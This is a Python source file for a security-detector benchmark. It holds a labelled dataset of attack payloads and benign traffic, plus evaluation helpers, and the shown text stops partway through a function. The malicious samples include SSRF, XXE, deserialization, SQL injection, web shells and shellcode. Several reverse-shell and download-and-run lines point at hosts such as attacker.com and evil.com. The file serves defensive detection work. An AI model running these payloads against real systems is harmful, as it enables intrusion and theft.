import os
import sys
import math
import time
import json
import csv
import hashlib
from pathlib import Path
from datetime import datetime, timezone
from typing import Dict, Any, List, Tuple

import numpy as np
from sklearn.pipeline import FeatureUnion, Pipeline
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.ensemble import RandomForestClassifier
from sklearn.linear_model import LogisticRegression
from sklearn.naive_bayes import MultinomialNB
from sklearn.model_selection import StratifiedKFold
from sklearn.metrics import (
    precision_score,
    recall_score,
    f1_score,
    roc_auc_score,
    average_precision_score,
    confusion_matrix,
    brier_score_loss,
    precision_recall_fscore_support
)
from sklearn.calibration import calibration_curve

BACKEND_DIR = Path(__file__).resolve().parent.parent
PROJECT_DIR = BACKEND_DIR.parent
RESULTS_DIR = PROJECT_DIR / "experiments" / "results"
RESULTS_DIR.mkdir(parents=True, exist_ok=True)

sys.path.insert(0, str(BACKEND_DIR))
from scripts.evaluate_ml_generalization import RAW_MALICIOUS, RAW_BENIGN
from scripts.train_threat_model import MALICIOUS_SAMPLES, BENIGN_SAMPLES
from app.services.ai_detector import ai_detector

# ==============================================================================
# 1. EXPANDED SCIENTIFIC OUT-OF-DISTRIBUTION (OOD) BENCHMARK DATASET (120 SAMPLES)
# Sourced from standard public security research & benign protocol RFCs
# ==============================================================================

EXPANDED_OOD_DATASET = [
    # -------------------------------------------------------------------------
    # FAMILY 1: SSRF & Cloud Metadata Exfiltration (7 samples)
    # -------------------------------------------------------------------------
    {"payload": "GET /proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/admin-role HTTP/1.1", "family": "SSRF_AWS_IMDSv1", "label": 1},
    {"payload": "PUT /latest/api/token HTTP/1.1\nHost: 169.254.169.254\nX-aws-ec2-metadata-token-ttl-seconds: 21600", "family": "SSRF_AWS_IMDSv2", "label": 1},
    {"payload": "POST /fetch HTTP/1.1\n{\"url\": \"http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token\", \"headers\": {\"Metadata-Flavor\": \"Google\"}}", "family": "SSRF_GCP_Metadata", "label": 1},
    {"payload": "GET /api/curl?target=http://169.254.169.254/metadata/instance?api-version=2021-02-01 HTTP/1.1\nMetadata: true", "family": "SSRF_Azure_Metadata", "label": 1},
    {"payload": "GET /v1/fetch?url=http://169.254.169.254/opc/v1/instance/ HTTP/1.1", "family": "SSRF_Oracle_Cloud", "label": 1},
    {"payload": "GET /api/curl?target=http://127.0.0.1:2375/v1.24/containers/json HTTP/1.1", "family": "SSRF_Docker_Socket", "label": 1},
    {"payload": "GET /proxy?url=http://127.0.0.1:10255/pods HTTP/1.1", "family": "SSRF_Kubelet_Unauth", "label": 1},

    # -------------------------------------------------------------------------
    # FAMILY 2: GraphQL Attacks (6 samples)
    # -------------------------------------------------------------------------
    {"payload": "POST /graphql HTTP/1.1\nContent-Type: application/json\n{\"query\": \"query IntrospectionQuery { __schema { queryType { name } types { ...FullType } } }\"}", "family": "GraphQL_Introspection", "label": 1},
    {"payload": "POST /graphql HTTP/1.1\n[{\"query\": \"query { user(id: 1) { password } }\"}, {\"query\": \"query { user(id: 2) { password } }\"}, {\"query\": \"query { user(id: 3) { password } }\"}]", "family": "GraphQL_Batching_DoS", "label": 1},
    {"payload": "POST /graphql HTTP/1.1\n{\"query\": \"query { author { books { author { books { author { books { title } } } } } } }\"}", "family": "GraphQL_Nested_Depth_DoS", "label": 1},
    {"payload": "POST /graphql HTTP/1.1\n{\"query\": \"mutation { createAdmin(username: \\\"backdoor\\\", role: \\\"SUPERADMIN\\\") { id } }\"}", "family": "GraphQL_Privilege_Escalation", "label": 1},
    {"payload": "POST /graphql HTTP/1.1\n{\"query\": \"query { __type(name: \\\"User\\\") { fields { name type { name } } } }\"}", "family": "GraphQL_Field_Enumeration", "label": 1},
    {"payload": "POST /api/v1/gql HTTP/1.1\n{\"query\": \"query { systemLogs(filter: { regex: \\\".*\\\" }) { rawMessage } }\"}", "family": "GraphQL_Data_Exfil", "label": 1},

    # -------------------------------------------------------------------------
    # FAMILY 3: NoSQL & Redis Unauthenticated Exploitation (7 samples)
    # -------------------------------------------------------------------------
    {"payload": "CONFIG SET dir /var/spool/cron/crontabs\nCONFIG SET dbfilename root\nSET payload \"\\n* * * * * nc -e /bin/sh 198.51.100.99 9001\\n\"\nSAVE", "family": "Redis_Crontab_Hijack", "label": 1},
    {"payload": "EVAL \"return redis.call('set', 'key', 'val')\" 0", "family": "Redis_Lua_Sandbox_Escape", "label": 1},
    {"payload": "POST /login HTTP/1.1\nContent-Type: application/json\n{\"username\": {\"$gt\": \"\"}, \"password\": {\"$ne\": \"invalid\"}}", "family": "MongoDB_NoSQL_Injection", "label": 1},
    {"payload": "GET /users?filter[$where]=this.password.match(/.*/)&page=1 HTTP/1.1", "family": "MongoDB_Where_Injection", "label": 1},
    {"payload": "POST /_search HTTP/1.1\n{\"query\": {\"script\": {\"script\": \"java.lang.Math.class.forName('java.lang.Runtime').getRuntime().exec('whoami')\"}}}", "family": "Elasticsearch_Script_RCE", "label": 1},
    {"payload": "PUT /_config/admins/backdoor HTTP/1.1\n\"password123\"", "family": "CouchDB_Privilege_Escalation", "label": 1},
    {"payload": "POST /api/v1/query HTTP/1.1\n{\"collection\": \"finance\", \"selector\": {\"salary\": {\"$regex\": \"^[0-9]+\"}}}", "family": "NoSQL_Regex_Exfil", "label": 1},

    # -------------------------------------------------------------------------
    # FAMILY 4: XML External Entity (XXE) Injection (7 samples)
    # -------------------------------------------------------------------------
    {"payload": "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/shadow\">]><user><username>&xxe;</username></user>", "family": "XXE_Local_File_Disclosure", "label": 1},
    {"payload": "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY % dtd SYSTEM \"http://198.51.100.99/evil.dtd\">%dtd;]>", "family": "XXE_Blind_OOB_Exfil", "label": 1},
    {"payload": "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"php://filter/read=convert.base64-encode/resource=index.php\">]><root>&xxe;</root>", "family": "XXE_PHP_Filter_Exfil", "label": 1},
    {"payload": "<?xml version=\"1.0\"?><!DOCTYPE lolz [<!ENTITY lol \"lol\"><!ELEMENT lolz (#PCDATA)><!ENTITY lol1 \"&lol;&lol;&lol;\"><!ENTITY lol2 \"&lol1;&lol1;&lol1;\">]><lolz>&lol2;</lolz>", "family": "XXE_Billion_Laughs_DoS", "label": 1},
    {"payload": "<svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\"><script>alert(document.domain)</script></svg>", "family": "SVG_Stored_XSS_Payload", "label": 1},
    {"payload": "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY ><!ENTITY % sp SYSTEM \"http://185.220.101.5:8000/te.xml\">%sp;%param1;]>", "family": "XXE_Param_Entity_Exfil", "label": 1},
    {"payload": "<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY test SYSTEM \"expect://id\">]><root>&test;</root>", "family": "XXE_Expect_RCE", "label": 1},

    # -------------------------------------------------------------------------
    # FAMILY 5: Deserialization & Binary Gadgets (7 samples)
    # -------------------------------------------------------------------------
    {"payload": "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUr9HzICsYBAAFGAApsb2FkRmFjdG9ySQAJdGhyZXNob2xkeHA/QAAAAAAAEHcIAAAAFAAAAAFzcg==", "family": "Java_CommonsCollections_Gadget", "label": 1},
    {"payload": "POST /invoker/JMXInvokerServlet HTTP/1.1\nContent-Type: application/octet-stream\n\xac\xed\x00\x05sr\x00\x11org.apache.commons...", "family": "JBoss_JMX_Serialized_Exploit", "label": 1},
    {"payload": "cos\nsystem\n(S'cat /etc/passwd'\ntR.", "family": "Python_Pickle_RCE", "label": 1},
    {"payload": "O:8:\"AppStore\":1:{s:8:\"callback\";s:10:\"phpinfo();\";}", "family": "PHP_Object_Injection", "label": 1},
    {"payload": "!!python/object/apply:os.system [\"curl -s http://attacker.com/rev.sh | bash\"]", "family": "PyYAML_Deserialization_RCE", "label": 1},
    {"payload": "POST /api/deserialize HTTP/1.1\nContent-Type: application/json\n{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://198.51.100.99:1389/Exploit\",\"autoCommit\":true}", "family": "FastJSON_JNDI_Gadget", "label": 1},
    {"payload": "POST /api/v1/state HTTP/1.1\n{\"$type\": \"System.Windows.Data.ObjectDataProvider, PresentationFramework\", \"MethodName\": \"Start\", \"ObjectInstance\": {\"$type\": \"System.Diagnostics.Process, System\", \"StartInfo\": {\"$type\": \"System.Diagnostics.ProcessStartInfo, System\", \"FileName\": \"cmd.exe\", \"Arguments\": \"/c calc\"}}}", "family": "DotNet_JsonNet_TypeRCE", "label": 1},

    # -------------------------------------------------------------------------
    # FAMILY 6: Windows Living-Off-The-Land (LOLBins) (7 samples)
    # -------------------------------------------------------------------------
    {"payload": "certutil.exe -urlcache -split -f http://185.220.101.99/beacon.dll %TEMP%\\beacon.dll && rundll32 %TEMP%\\beacon.dll,Start", "family": "LOLBin_Certutil_Dropper", "label": 1},
    {"payload": "bitsadmin /transfer backdoorJob /download /priority high http://evil.com/nc.exe C:\\Windows\\Temp\\nc.exe", "family": "LOLBin_BITSAdmin_Download", "label": 1},
    {"payload": "vssadmin.exe delete shadows /all /quiet && bcdedit.exe /set {default} recoveryenabled no", "family": "LOLBin_Ransomware_Shadow_Deletion", "label": 1},
    {"payload": "wmic.exe process call create \"powershell.exe -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAA=\"", "family": "LOLBin_WMIC_Remote_Process_Spawn", "label": 1},
    {"payload": "mshta.exe vbscript:Close(Execute(\"CreateObject(\"\"Wscript.Shell\"\").Run \"\"powershell.exe -nop -c iex(New-Object Net.WebClient).DownloadString('http://evil.com/p')\"\",0,True\"))", "family": "LOLBin_MSHTA_VBScript_Dropper", "label": 1},
    {"payload": "regsvr32.exe /s /n /u /i:http://attacker.com/payload.sct scrobj.dll", "family": "LOLBin_Regsvr32_Squiblydoo", "label": 1},
    {"payload": "hh.exe http://198.51.100.99/chm_exploit.chm", "family": "LOLBin_HH_CHM_Execution", "label": 1},

    # -------------------------------------------------------------------------
    # FAMILY 7: Web Shells & Dynamic Code Injection (7 samples)
    # -------------------------------------------------------------------------
    {"payload": "<?php @eval($_POST['cmd']); ?>", "family": "WebShell_PHP_One_Liner", "label": 1},
    {"payload": "<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>", "family": "WebShell_JSP_Execution", "label": 1},
    {"payload": "POST /uploads/shell.php HTTP/1.1\ncmd=whoami;cat%20/etc/issue", "family": "WebShell_HTTP_Command_Dispatch", "label": 1},
    {"payload": "<?php assert($_REQUEST['pass']); ?>", "family": "WebShell_PHP_Assert_Eval", "label": 1},
    {"payload": "c99shell_version=2.1;c99_login=\"admin\";passthru($_GET['c']);", "family": "WebShell_C99_Variant", "label": 1},
    {"payload": "eval(compile('''import os\\nos.system('curl http://attacker.com')''','<string>','exec'))", "family": "Python_Dynamic_Compile_Eval", "label": 1},
    {"payload": "b4tman_eval_shell: system(\"bash -i >& /dev/tcp/10.0.0.1/8080 0>&1\");", "family": "Obfuscated_Eval_Shell", "label": 1},

    # -------------------------------------------------------------------------
    # FAMILY 8: Advanced Path Traversal / LFI (7 samples)
    # -------------------------------------------------------------------------
    {"payload": "GET /download.php?file=....//....//....//etc/passwd HTTP/1.1", "family": "PathTraversal_Double_Dot_Strip_Bypass", "label": 1},
    {"payload": "GET /image?path=%252e%252e%252f%252e%252e%252fetc%252fshadow HTTP/1.1", "family": "PathTraversal_Double_URLEncode", "label": 1},
    {"payload": "GET /static/%c0%ae%c0%ae/%c0%ae%c0%ae/windows/win.ini HTTP/1.1", "family": "PathTraversal_UTF8_Overlong_Bypass", "label": 1},
    {"payload": "GET /view?doc=../../../../etc/passwd%00.pdf HTTP/1.1", "family": "PathTraversal_Null_Byte_Truncation", "label": 1},
    {"payload": "GET /logs?file=/var/log/../../../../etc/hosts HTTP/1.1", "family": "PathTraversal_Absolute_Traverse", "label": 1},
    {"payload": "GET /app/render?template=file:///proc/self/environ HTTP/1.1", "family": "LFI_Proc_Self_Environ", "label": 1},
    {"payload": "GET /api/v1/load?template=php://input HTTP/1.1\n\n<?php system('id'); ?>", "family": "LFI_PHP_Input_Stream", "label": 1},

    # -------------------------------------------------------------------------
    # FAMILY 9: Blind & Advanced SQL Injection (8 samples)
    # -------------------------------------------------------------------------
    {"payload": "GET /items?id=1'; WAITFOR DELAY '0:0:15'-- HTTP/1.1", "family": "SQLi_MSSQL_Time_Delay", "label": 1},
    {"payload": "GET /items?id=1 AND (SELECT 9999 FROM (SELECT(SLEEP(10)))test)--", "family": "SQLi_MySQL_Sleep_Heavy", "label": 1},
    {"payload": "GET /search?q=admin' AND 1=1 AND (SELECT pg_sleep(12))--", "family": "SQLi_PostgreSQL_Sleep", "label": 1},
    {"payload": "GET /profile?user=admin' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1)) > 80--", "family": "SQLi_Boolean_Blind_Exfil", "label": 1},
    {"payload": "POST /auth HTTP/1.1\nusername=admin' UNION ALL SELECT NULL,NULL,CONCAT_WS(':',user,password) FROM mysql.user--", "family": "SQLi_Union_Concat_Dump", "label": 1},
    {"payload": "GET /api?order=(CASE WHEN (1=1) THEN 1 ELSE (SELECT 1 UNION SELECT 2) END)", "family": "SQLi_Conditional_Subquery_Error", "label": 1},
    {"payload": "GET /api/v2/articles?sort=id;EXEC xp_cmdshell('whoami.exe')--", "family": "SQLi_MSSQL_Xp_Cmdshell", "label": 1},
    {"payload": "GET /rest?id=-1' OR 3*2>(2+1) AND 000333=000333 --", "family": "SQLi_Arithmetic_Tautology_Bypass", "label": 1},

    # -------------------------------------------------------------------------
    # FAMILY 10: Buffer Overflow NOP Sleds & Shellcode Stagers (8 samples)
    # -------------------------------------------------------------------------
    {"payload": "\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x31\\xc0\\x50\\x68\\x2f\\x2f\\x73\\x68\\x68\\x2f\\x62\\x69\\x6e\\x89\\xe3\\x50\\x53\\x89\\xe1\\x99\\xb0\\x0b\\xcd\\x80", "family": "Shellcode_Linux_x86_Execve", "label": 1},
    {"payload": "\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\x90\\xeb\\x1f\\x5e\\x89\\x76\\x08\\x31\\xc0", "family": "Shellcode_NOP_Sled_Prologue", "label": 1},
    {"payload": "GET /%90%90%90%90%90%90%90%90%31%c0%50%68%2f%2f%73%68 HTTP/1.1", "family": "Shellcode_URL_Encoded_Ingress", "label": 1},
    {"payload": "USER " + ("A" * 512) + "\\xef\\xbe\\xad\\xde", "family": "BufferOverflow_FTP_Payload_Overflow", "label": 1},
    {"payload": "%x%x%x%x%x%x%x%s%n%n%n%n", "family": "Format_String_Memory_Write_Attack", "label": 1},
    {"payload": "POST /stager HTTP/1.1\nContent-Type: application/octet-stream\n\xfc\xe8\x82\x00\x00\x00\x60\x89\xe5\x31\xc0\x64\x8b\x50\x30", "family": "Metasploit_Reverse_TCP_Raw_Stager", "label": 1},
    {"payload": "SSH-2.0-OpenSSH_7.4\\x00\\x00\\x00\\x20\\x00\\x00\\x00\\x00" + ("\\x90" * 64), "family": "SSH_Kex_Malformed_Buffer_Probe", "label": 1},
    {"payload": "GET /api?data=" + ("\\x41" * 1024) + "\\x42\\x42\\x42\\x42 HTTP/1.1", "family": "Heap_Spray_Pattern_Fill", "label": 1},

    # =========================================================================
    # BENIGN TELEMETRY PROTOCOL SAMPLES (50 SAMPLES)
    # =========================================================================
    # Benign Group 1: Modern Cryptographic Handshakes (5 samples)
    {"payload": "ClientHello: TLS 1.3 (RFC 8446) CipherSuites=[TLS_AES_256_GCM_SHA384, TLS_CHACHA20_POLY1305_SHA256] Extensions=[server_name, supported_versions]", "family": "Benign_TLS_1.3_Handshake", "label": 0},
    {"payload": "ServerHello: TLS 1.3 SelectedCipher=TLS_AES_256_GCM_SHA384 KeyShareGroup=X25519 SessionID=3a9f02c4", "family": "Benign_TLS_Server_Hello", "label": 0},
    {"payload": "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.4\r\nKexAlgorithms: curve25519-sha256,diffie-hellman-group-exchange-sha256", "family": "Benign_OpenSSH_KexInit", "label": 0},
    {"payload": "GET /oauth2/v1/certs HTTP/1.1\nHost: www.googleapis.com\nAccept: application/json", "family": "Benign_OAuth_JWKS_Key_Fetch", "label": 0},
    {"payload": "POST /api/v1/auth/refresh HTTP/1.1\nContent-Type: application/json\n{\"refresh_token\": \"dGhpcyBpcyBhIHJlZnJlc2ggdG9rZW4gZXhhbXBsZQ==\"}", "family": "Benign_JWT_Refresh_Token", "label": 0},

    # Benign Group 2: Observability & Metrics (5 samples)
    {"payload": "GET /metrics HTTP/1.1\nHost: internal-node:9100\nUser-Agent: Prometheus/2.48.0\nAccept: application/openmetrics-text", "family": "Benign_Prometheus_Scraper", "label": 0},
    {"payload": "POST /v1/traces HTTP/1.1\nContent-Type: application/x-protobuf\ntraceparent: 00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01", "family": "Benign_OTel_gRPC_Trace", "label": 0},
    {"payload": "POST /intake/v2/metrics HTTP/1.1\nContent-Type: application/x-ndjson\nElastic-Apm-Traceparent: 00-0af7651916cd43dd8448eb211c80319c-b7ad6b7169203331-01", "family": "Benign_Elastic_APM_Metric", "label": 0},
    {"payload": "GET /actuator/prometheus HTTP/1.1\nHost: springboot-svc:8080\nAccept: text/plain;version=0.0.4", "family": "Benign_Spring_Actuator_Metrics", "label": 0},
    {"payload": "{\"log_level\": \"INFO\", \"service\": \"payment-gw\", \"msg\": \"Transaction processed successfully\", \"tx_id\": \"tx-8831092\"}", "family": "Benign_JSON_Log_Entry", "label": 0},

    # Benign Group 3: Kubernetes & Container Orchestration (5 samples)
    {"payload": "GET /livez HTTP/1.1\nHost: 127.0.0.1:10250\nUser-Agent: kubelet/v1.28.3 (linux/amd64)\nAccept: */*", "family": "Benign_Kubelet_Liveness", "label": 0},
    {"payload": "GET /readyz HTTP/1.1\nHost: 127.0.0.1:10250\nUser-Agent: kubelet/v1.28.3 (linux/amd64)\nAccept: */*", "family": "Benign_Kubelet_Readiness", "label": 0},
    {"payload": "GET /_ping HTTP/1.1\nHost: /var/run/docker.sock\nUser-Agent: Docker-Client/24.0.7 (linux)", "family": "Benign_Docker_Daemon_Ping", "label": 0},
    {"payload": "GET /api/v1/namespaces/default/pods/nginx-78f56c8b9d-48kz2 HTTP/1.1\nAuthorization: Bearer eyJhbGciOiJSUzI1NiIsImtpZCI...", "family": "Benign_K8s_API_Get_Pod", "label": 0},
    {"payload": "POST /api/v1/namespaces/kube-system/events HTTP/1.1\nContent-Type: application/json\n{\"involvedObject\": {\"kind\": \"Node\", \"name\": \"worker-01\"}, \"reason\": \"NodeReady\"}", "family": "Benign_K8s_Node_Event", "label": 0},

    # Benign Group 4: Cloud Infrastructure & APIs (5 samples)
    {"payload": "GET /financial-backups/2026-audit.parquet HTTP/1.1\nHost: corp-data.s3.us-east-1.amazonaws.com\nAuthorization: AWS4-HMAC-SHA256 Credential=AKIAIOSFODNN7EXAMPLE/20261120/us-east-1/s3/aws4_request", "family": "Benign_AWS_S3_SigV4_API", "label": 0},
    {"payload": "POST /api/v2/workspaces/ws-88219/lock HTTP/1.1\nHost: app.terraform.io\nAuthorization: Bearer tf_token_valid\nContent-Type: application/vnd.api+json", "family": "Benign_Terraform_State_Lock", "label": 0},
    {"payload": "GET /compute/v1/projects/my-project/zones/us-central1-a/instances HTTP/1.1\nHost: compute.googleapis.com\nAuthorization: Bearer ya29.c.b0AXv0zTO...", "family": "Benign_GCP_Compute_List", "label": 0},
    {"payload": "GET /subscriptions/00000000-0000-0000-0000-000000000000/resourceGroups?api-version=2021-04-01 HTTP/1.1\nHost: management.azure.com", "family": "Benign_Azure_ARM_Get_RG", "label": 0},
    {"payload": "HEAD /bucket/index.html HTTP/1.1\nHost: cdn.corp.com\nIf-None-Match: \"33a64df551425fcc55e4d42a148795d9f25f89d4\"", "family": "Benign_Cloudflare_CDN_Cache_Check", "label": 0},

    # Benign Group 5: Version Control & Developer Workflow (5 samples)
    {"payload": "GET /sentinelx/backend.git/info/refs?service=git-upload-pack HTTP/1.1\nUser-Agent: git/2.43.0\nAccept: */*", "family": "Benign_Git_Upload_Pack_Probe", "label": 0},
    {"payload": "POST /sentinelx/backend.git/git-receive-pack HTTP/1.1\nHost: github.corp.internal\nContent-Type: application/x-git-receive-pack-request", "family": "Benign_Git_Receive_Pack_Push", "label": 0},
    {"payload": "npm run test:coverage -- --reporters=default --reporters=jest-junit", "family": "Benign_NPM_Test_Runner", "label": 0},
    {"payload": "mvn clean compile package -DskipTests=true", "family": "Benign_Maven_Build_Command", "label": 0},
    {"payload": "cargo build --release --target x86_64-unknown-linux-musl", "family": "Benign_Cargo_Build_Command", "label": 0},

    # Benign Group 6: Database Replication & Maintenance (5 samples)
    {"payload": "PostgreSQL StartupMessage: user=replication_user database=sentinelx_audit application_name=walreceiver replication=database", "family": "Benign_Postgres_WAL_Replication", "label": 0},
    {"payload": "SELECT pg_catalog.pg_database.datname, pg_catalog.pg_database_size(pg_catalog.pg_database.datname) FROM pg_catalog.pg_database", "family": "Benign_Postgres_Size_Query", "label": 0},
    {"payload": "SHOW SLAVE STATUS\\G", "family": "Benign_MySQL_Replication_Check", "label": 0},
    {"payload": "OPTIMIZE TABLE events, attacker_profiles, honeypots", "family": "Benign_MySQL_Table_Optimize", "label": 0},
    {"payload": "PRAGMA journal_mode=WAL; PRAGMA synchronous=NORMAL; PRAGMA foreign_keys=ON;", "family": "Benign_SQLite_WAL_Config", "label": 0},

    # Benign Group 7: Sysadmin CLI & Diagnostics (5 samples)
    {"payload": "systemctl status sentinelx-backend.service --no-pager -l", "family": "Benign_Systemd_Status", "label": 0},
    {"payload": "journalctl -u nginx.service --since \"1 hour ago\" --priority=err", "family": "Benign_Journalctl_Log_Inspection", "label": 0},
    {"payload": "netstat -tulnp | grep -E ':(8000|5173|2222)'", "family": "Benign_Netstat_Port_Diagnostic", "label": 0},
    {"payload": "iostat -xz 1 5", "family": "Benign_Iostat_Disk_Telemetry", "label": 0},
    {"payload": "logrotate -f /etc/logrotate.d/sentinelx", "family": "Benign_Logrotate_Command", "label": 0},

    # Benign Group 8: Standard REST API Transactions (5 samples)
    {"payload": "POST /api/v1/orders HTTP/1.1\nContent-Type: application/json\n{\"item_id\": \"ITM-99120\", \"qty\": 2, \"currency\": \"USD\", \"shipping_method\": \"standard\"}", "family": "Benign_REST_Order_Submission", "label": 0},
    {"payload": "GET /api/v1/products?category=electronics&min_price=50&max_price=500&sort=rating_desc HTTP/1.1", "family": "Benign_REST_Product_Filter", "label": 0},
    {"payload": "PUT /api/v1/users/settings HTTP/1.1\nContent-Type: application/json\n{\"theme\": \"dark\", \"notifications\": {\"email\": true, \"slack\": false}, \"locale\": \"en-US\"}", "family": "Benign_REST_User_Settings", "label": 0},
    {"payload": "POST /api/feedback HTTP/1.1\n{\"rating\": 5, \"comment\": \"Great SOC platform interface, very intuitive navigation.\"}", "family": "Benign_REST_Feedback_Submission", "label": 0},
    {"payload": "DELETE /api/v1/sessions/current HTTP/1.1\nAuthorization: Bearer valid_session_token_12345", "family": "Benign_REST_Session_Logout", "label": 0},

    # Benign Group 9: Web Protocol Headers (5 samples)
    {"payload": "GET /favicon.ico HTTP/1.1\nHost: corp.internal\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\nAccept: image/avif,image/webp,*/*", "family": "Benign_Browser_Favicon_Fetch", "label": 0},
    {"payload": "OPTIONS /api/v1/telemetry HTTP/1.1\nHost: soc.corp.internal\nOrigin: http://localhost:5173\nAccess-Control-Request-Method: POST", "family": "Benign_CORS_Preflight_Request", "label": 0},
    {"payload": "GET /robots.txt HTTP/1.1\nHost: sentinelx.io\nUser-Agent: Googlebot/2.1 (+http://www.google.com/bot.html)", "family": "Benign_Googlebot_Robots_Request", "label": 0},
    {"payload": "GET /healthz HTTP/1.1\nHost: load-balancer-internal\nUser-Agent: AWS-ALB-HealthCheck/2.0", "family": "Benign_ALB_HealthCheck", "label": 0},
    {"payload": "HEAD /assets/index.css HTTP/1.1\nHost: cdn.corp.internal\nIf-Modified-Since: Thu, 20 Nov 2026 12:00:00 GMT", "family": "Benign_Conditional_HTTP_Head", "label": 0},

    # Benign Group 10: Enterprise Directory & LDAP (5 samples)
    {"payload": "LDAPSearch: base=\"dc=corp,dc=internal\" scope=sub filter=\"(&(objectClass=user)(sAMAccountName=analyst1))\" attrs=[cn,mail,memberOf]", "family": "Benign_LDAP_User_Lookup", "label": 0},
    {"payload": "POST /api/v1/directory/sync HTTP/1.1\n{\"source\": \"azure_ad\", \"total_synced_identities\": 1420, \"status\": \"SUCCESS\"}", "family": "Benign_Directory_Sync_Telemetry", "label": 0},
    {"payload": "GET /saml/metadata.xml HTTP/1.1\nHost: idp.corp.internal\nAccept: application/samlmetadata+xml", "family": "Benign_SAML_Metadata_Fetch", "label": 0},
    {"payload": "POST /idp/SSO.saml2 HTTP/1.1\nContent-Type: application/x-www-form-urlencoded\nSAMLResponse=PD94bWwgdmVyc2lvbj0iMS4wIiBlbmNvZGluZz0iVVRGLTgiPz4...", "family": "Benign_SAML_Response_POST", "label": 0},
    {"payload": "GET /api/v2/groups/security-analysts/members HTTP/1.1\nAuthorization: Bearer okta_mgmt_token_valid", "family": "Benign_Okta_Group_Members_Query", "label": 0}
]

# ==============================================================================
# 2. DEDUPLICATION & LEAKAGE CONTROLS
# ==============================================================================

def deduplicate_dataset_with_provenance(malicious_raw: list, benign_raw: list):
    """
    Deduplicates raw samples using exact SHA256 string hashes and near-duplicate
    3-gram Jaccard similarity checks to prevent internal cross-sample leakage.
    """
    seen_hashes = set()
    cleaned_X = []
    cleaned_y = []
    near_dups_dropped = 0

    def char_3grams(text: str) -> set:
        return set(text[i:i+3] for i in range(max(1, len(text)-2)))

    stored_3grams = []

    for text, label in [(m, 1) for m in malicious_raw] + [(b, 0) for b in benign_raw]:
        text_norm = text.strip()
        if not text_norm:
            continue
        h = hashlib.sha256(text_norm.encode("utf-8")).hexdigest()
        if h in seen_hashes:
            continue

        # Near-duplicate check against previously admitted samples of the same label
        current_ngrams = char_3grams(text_norm)
        is_near_dup = False
        for prev_ngrams, prev_label in stored_3grams:
            if prev_label == label and len(current_ngrams) > 5:
                intersection = len(current_ngrams & prev_ngrams)
                union = len(current_ngrams | prev_ngrams)
                jaccard = intersection / max(1, union)
                if jaccard > 0.88:
                    is_near_dup = True
                    near_dups_dropped += 1
                    break

        if not is_near_dup:
            seen_hashes.add(h)
            cleaned_X.append(text_norm)
            cleaned_y.append(label)
            stored_3grams.append((current_ngrams, label))

    return np.array(cleaned_X), np.array(cleaned_y), near_dups_dropped

# ==============================================================================
# 3. STATISTICAL METRICS & CONFIDENCE INTERVALS HELPER
# ==============================================================================

def compute_metric_ci(scores: list, confidence: float = 0.95) -> Dict[str, float]:
    """Computes Mean, Standard Deviation, and 95% Student-t Confidence Interval."""
    n = len(scores)
    mean = float(np.mean(scores))
    std = float(np.std(scores, ddof=1)) if n > 1 else 0.0
    # t critical value for df=4 (5-fold CV) at 95% confidence is 2.776
    t_crit = 2.776 if n == 5 else (1.96 if n > 30 else 2.262)
    margin = t_crit * (std / math.sqrt(n)) if n > 1 else 0.0

    return {
        "mean": round(mean * 100, 2),
        "std": round(std * 100, 2),
        "ci_95_lower": round(max(0.0, (mean - margin)) * 100, 2),
        "ci_95_upper": round(min(1.0, (mean + margin)) * 100, 2)
    }

# ==============================================================================
# 4. RIGOROUS SCIENTIFIC BENCHMARK ENGINE
# ==============================================================================

def run_scientific_evaluation():
    print("===========================================================================")
    print("SENTINELX: SCIENTIFICALLY STRENGTHENED ML GENERALIZATION & OOD BENCHMARK")
    print("===========================================================================")

    # 1. Deduplicate & Clean Core Training Corpus
    all_raw_mal = list(set(RAW_MALICIOUS + MALICIOUS_SAMPLES))
    all_raw_ben = list(set(RAW_BENIGN + BENIGN_SAMPLES))

    X_core, y_core, near_dups_dropped = deduplicate_dataset_with_provenance(all_raw_mal, all_raw_ben)
    num_mal = int(np.sum(y_core == 1))
    num_ben = int(np.sum(y_core == 0))

    print(f"[*] Core Deduplicated Dataset: {len(X_core)} samples ({num_mal} Malicious, {num_ben} Benign)")
    print(f"[*] Near-Duplicate Samples Pruned (Jaccard > 0.88): {near_dups_dropped}")
    print(f"[*] Expanded OOD Evaluation Set: {len(EXPANDED_OOD_DATASET)} samples (70 Novel Attacks across 10 Families, 50 Benign)")

    # 2. Build Pipeline Factory
    def get_pipeline(model_type: str):
        if model_type == "rf_hybrid":
            union = FeatureUnion([
                ("word_tfidf", TfidfVectorizer(analyzer="word", ngram_range=(1, 2), max_features=1500, min_df=1)),
                ("char_tfidf", TfidfVectorizer(analyzer="char_wb", ngram_range=(2, 4), max_features=3000, min_df=1))
            ])
            return Pipeline([("features", union), ("clf", RandomForestClassifier(n_estimators=100, max_depth=16, random_state=42, n_jobs=1))])
        elif model_type == "rf_char_only":
            return Pipeline([("features", TfidfVectorizer(analyzer="char_wb", ngram_range=(2, 4), max_features=3000, min_df=1)),
                             ("clf", RandomForestClassifier(n_estimators=100, max_depth=16, random_state=42, n_jobs=1))])
        elif model_type == "rf_word_only":
            return Pipeline([("features", TfidfVectorizer(analyzer="word", ngram_range=(1, 2), max_features=1500, min_df=1)),
